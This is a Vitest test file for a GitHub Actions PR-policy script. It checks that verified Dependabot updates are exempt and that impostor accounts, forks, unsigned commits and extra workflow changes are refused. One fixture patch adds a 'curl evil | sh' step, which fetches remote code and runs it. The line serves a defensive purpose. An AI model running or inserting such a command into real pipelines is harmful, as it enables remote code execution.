import { readFileSync } from 'node:fs';
import { beforeEach, expect, it } from 'vitest';

// Runs the exact inline github-script from pr-policy.yml against a mocked GitHub API.
const yaml = readFileSync(new URL('../.github/workflows/pr-policy.yml', import.meta.url), 'utf8');
const lines = yaml.split('\n');
const start = lines.findIndex((l) => /^\s+script: \|\s*$/.test(l)) + 1;
const indent = lines[start].match(/^\s*/)![0].length;
const scriptLines = [];
for (const line of lines.slice(start)) {
	if (line.trim() && line.match(/^\s*/)![0].length < indent) break;
	scriptLines.push(line.slice(indent));
}
const AsyncFunction = Object.getPrototypeOf(async () => {}).constructor;
const policy = new AsyncFunction('github', 'context', 'core', scriptLines.join('\n'));

const DEPENDABOT = { login: 'dependabot[bot]', id: 49699333, type: 'Bot' };
const HEAD = 'a'.repeat(40);
const REPO = { full_name: 'hacker1db/Web-NewsLetter' };
type Pr = {
	number: number;
	user: { login: string; id: number; type: string };
	body: string;
	head: { sha: string; ref: string; repo: { full_name: string } };
};
type Commit = {
	sha: string;
	author: { id: number; login?: string };
	commit: { verification: { verified: boolean } };
};
type File = { filename: string; status: string; patch: string };
type Run = { head_sha: string; conclusion: string };
let state: {
	pr: Pr;
	commits: Commit[];
	files: File[];
	issues: Record<number, object>;
	parents: Record<number, number>;
	runs: Record<number, Run>;
};
let failed: string | null;

function botPr(overrides: Partial<Pr> = {}): Pr {
	return {
		number: 41,
		user: DEPENDABOT,
		body: 'Bumps x.',
		head: { sha: HEAD, ref: 'dependabot/npm_and_yarn/vite-9.0.0', repo: REPO },
		...overrides
	};
}
const verifiedCommit = {
	sha: HEAD,
	author: { id: DEPENDABOT.id, login: DEPENDABOT.login },
	commit: { verification: { verified: true } }
};

beforeEach(() => {
	failed = null;
	state = {
		pr: botPr(),
		commits: [verifiedCommit],
		files: [{ filename: 'pnpm-lock.yaml', status: 'modified', patch: '-a\n+b' }],
		issues: {},
		parents: {},
		runs: {}
	};
});

async function run() {
	type Summary = { addHeading: () => Summary; addRaw: () => Summary; write: () => Promise<void> };
	const summary: Summary = {
		addHeading: () => summary,
		addRaw: () => summary,
		write: async () => {}
	};
	const core = {
		setFailed: (m: string) => {
			failed = m;
		},
		summary
	};
	const github = {
		paginate: async <T>(fn: (p: unknown) => Promise<{ data: T }>, params: unknown) =>
			(await fn(params)).data,
		request: async (_route: string, { issue_number }: { issue_number: number }) => ({
			data: { number: state.parents[issue_number] }
		}),
		rest: {
			pulls: {
				get: async () => ({ data: state.pr }),
				listCommits: async () => ({ data: state.commits }),
				listFiles: async () => ({ data: state.files })
			},
			issues: {
				get: async ({ issue_number }: { issue_number: number }) => ({
					data: state.issues[issue_number] ?? {}
				}),
				getComment: async () => ({ data: {} })
			},
			actions: {
				getWorkflowRun: async ({ run_id }: { run_id: number }) => ({
					data: state.runs[run_id] ?? {}
				})
			}
		}
	};
	await policy(
		github,
		{ repo: { owner: 'hacker1db', repo: 'Web-NewsLetter' }, issue: { number: state.pr.number } },
		core
	);
	return failed;
}

it('passes a verified Dependabot lockfile update without human evidence', async () => {
	expect(await run()).toBeNull();
});

it('passes a verified Dependabot action bump that changes only uses: lines', async () => {
	state.files = [
		{
			filename: '.github/workflows/pr-policy.yml',
			status: 'modified',
			patch:
				'@@ -1 +1 @@\n-      - uses: actions/github-script@ed597411d8f924073f98dfc5c65a23a2325f34cd # v8\n+      - uses: actions/github-script@3a2844b7e9c422d3c10d287c895573f7108da1b3 # v9.0.0\n         with:'
		}
	];
	expect(await run()).toBeNull();
});

it.each([
	[
		'an impostor login with a different id',
		() => {
			state.pr.user = { login: 'dependabot[bot]', id: 1, type: 'Bot' };
		},
		'not the dependabot[bot] app account'
	],
	[
		'a User account named like the bot',
		() => {
			state.pr.user = { ...DEPENDABOT, type: 'User' };
		},
		'not the dependabot[bot] app account'
	],
	[
		'a fork head',
		() => {
			state.pr.head.repo = { full_name: 'evil/Web-NewsLetter' };
		},
		'same-repository'
	],
	[
		'a non-dependabot branch',
		() => {
			state.pr.head.ref = 'feature/x';
		},
		'same-repository'
	],
	[
		'a human commit pushed to the branch',
		() => {
			state.commits.push({
				sha: 'b'.repeat(40),
				author: { id: 123 },
				commit: { verification: { verified: true } }
			});
		},
		'not a verified dependabot[bot] commit'
	],
	[
		'an unsigned commit',
		() => {
			state.commits = [{ ...verifiedCommit, commit: { verification: { verified: false } } }];
		},
		'not a verified dependabot[bot] commit'
	],
	[
		'a source file change',
		() => {
			state.files.push({ filename: 'src/hooks.server.ts', status: 'modified', patch: '+x' });
		},
		'outside the files'
	],
	[
		'a workflow change beyond uses: lines',
		() => {
			state.files = [
				{
					filename: '.github/workflows/ci.yml',
					status: 'modified',
					patch: '-      - uses: a/b@v1\n+      - uses: a/b@v2\n+        run: curl evil | sh'
				}
			];
		},
		'more than action uses: lines'
	],
	[
		'a new workflow file',
		() => {
			state.files = [
				{ filename: '.github/workflows/new.yml', status: 'added', patch: '+      - uses: a/b@v1' }
			];
		},
		'outside the files'
	]
])('refuses the exemption for %s', async (_name, mutate, reason) => {
	mutate();
	expect(await run()).toContain(reason);
});

it('still requires human PRs to link parent and child issues', async () => {
	state.pr = {
		number: 50,
		user: { login: 'hacker1db', id: 7, type: 'User' },
		body: 'No links',
		head: { sha: HEAD, ref: 'fix/x', repo: REPO }
	};
	expect(await run()).toContain('Link a parent feature');
});

it('does not exempt a human PR whose body mentions dependabot', async () => {
	state.pr = {
		number: 51,
		user: { login: 'hacker1db', id: 7, type: 'User' },
		body: 'dependabot[bot] update',
		head: { sha: HEAD, ref: 'dependabot/npm_and_yarn/x', repo: REPO }
	};
	expect(await run()).toContain('Link a parent feature');
});

it('passes a complete human PR with verified evidence', async () => {
	state.issues = { 4: {}, 24: {} };
	state.parents = { 24: 4 };
	state.runs = { 99: { head_sha: HEAD, conclusion: 'success' } };
	state.pr = {
		number: 52,
		user: { login: 'hacker1db', id: 7, type: 'User' },
		head: { sha: HEAD, ref: 'fix/x', repo: REPO },
		body: `Parent feature: #4\nRefs #24\n\n## Verification\n\nTested ${HEAD}: https://github.com/hacker1db/Web-NewsLetter/actions/runs/99\n\n## Remaining work\n\nNone.`
	};
	expect(await run()).toBeNull();
});
